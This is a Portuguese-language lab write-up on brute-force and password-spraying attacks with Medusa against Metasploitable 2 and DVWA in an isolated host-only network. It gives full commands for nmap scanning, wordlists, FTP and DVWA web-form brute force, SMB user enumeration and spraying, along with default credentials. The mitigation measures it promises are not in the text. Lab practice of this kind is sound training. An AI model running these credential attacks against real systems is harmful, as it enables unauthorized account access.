# Simulação de Ataques de Força Bruta com Kali Linux e Medusa

Projeto prático realizado em ambiente isolado (`Host-Only`) para simular ataques de força bruta e *password spraying* com o **Medusa** contra o **Metasploitable 2** e o **DVWA**, incluindo validação de acessos e medidas de mitigação.

---

## 1. Configuração do Ambiente

Duas máquinas virtuais no **Oracle VirtualBox** configuradas em rede interna (**Host-Only Adapter**):

| VM | Papel | Rede |
| :--- | :--- | :--- |
| **Kali Linux** | Atacante (Medusa e ferramentas de enumeração) | Host-Only |
| **Metasploitable 2** | Alvo (FTP, SMB e DVWA pré-instalado na porta 80) | Host-Only (`192.168.56.104`) |

### Verificação da rede e serviços

No **Metasploitable 2** (login padrão: `msfadmin` / `msfadmin`):
```bash
ifconfig
```

No **Kali Linux**:
```bash
ip a
ping -c 3 192.168.56.104
nmap -sV -p 21,80,139,445 192.168.56.104
```

---

## 2. Wordlists Simples

```bash
mkdir -p ~/lab-medusa && cd ~/lab-medusa

cat << 'EOF' > users.txt
root
admin
msfadmin
user
postgres
service
EOF

cat << 'EOF' > passwords.txt
123456
admin
password
msfadmin
user
toor
EOF
```

---

## 3. Ataques Simulados e Validação de Acessos

### A. Força Bruta em FTP (Porta 21)

**Comando:**
```bash
medusa -h 192.168.56.104 -U users.txt -P passwords.txt -M ftp -t 4
```

**Validação de acesso:**
```bash
ftp 192.168.56.104
# Dentro do FTP, após iniciar sessão com a credencial encontrada:
pwd
ls
quit
```

---

### B. Automação em Formulário Web — DVWA (Porta 80)

**1. Confirmar a resposta HTTP de uma tentativa inválida:**
```bash
curl -i -s -d "username=admin&password=errada&Login=Login" [http://192.168.56.104/dvwa/login.php](http://192.168.56.104/dvwa/login.php)
```
*(Se devolver `302 Found` com `Location: login.php`, usa esse cabeçalho como `DENY-SIGNAL`; caso devolva `"Login failed"` no corpo da resposta, substitui o sinal por `"Login failed"`.)*

**2. Comando Medusa (linha única):**
```bash
medusa -h 192.168.56.104 -U users.txt -P passwords.txt -M web-form -m FORM:"dvwa/login.php" -m DENY-SIGNAL:"Location: login.php" -m FORM-DATA:"post?username=^USER^&password=^PASS^&Login=Login" -t 2
```

**Validação de acesso:**
- Aceder a `http://192.168.56.104/dvwa/` no navegador do Kali Linux e iniciar sessão com as credenciais obtidas (ex.: `admin` / `password`).

---

### C. Enumeração de Utilizadores e Password Spraying em SMB (Porta 445)

**1. Enumerar utilizadores:**
```bash
enum4linux -U 192.168.56.104
```
*(Alternativa caso falhe devido ao SMBv1: `nmap --script smb-enum-users -p 445 192.168.56.104`.)*

Guardar os nomes encontrados no ficheiro `smb_users.txt`.

**2. Password spraying:**
```bash
medusa -h 192.168.56.104 -U smb_users.txt -p msfadmin -e s -M smbnt -t 4
```

**Validação de acesso:**
```bash
smbclient -L //192.168.56.104 -U msfadmin --option="client min protocol=NT1"
```
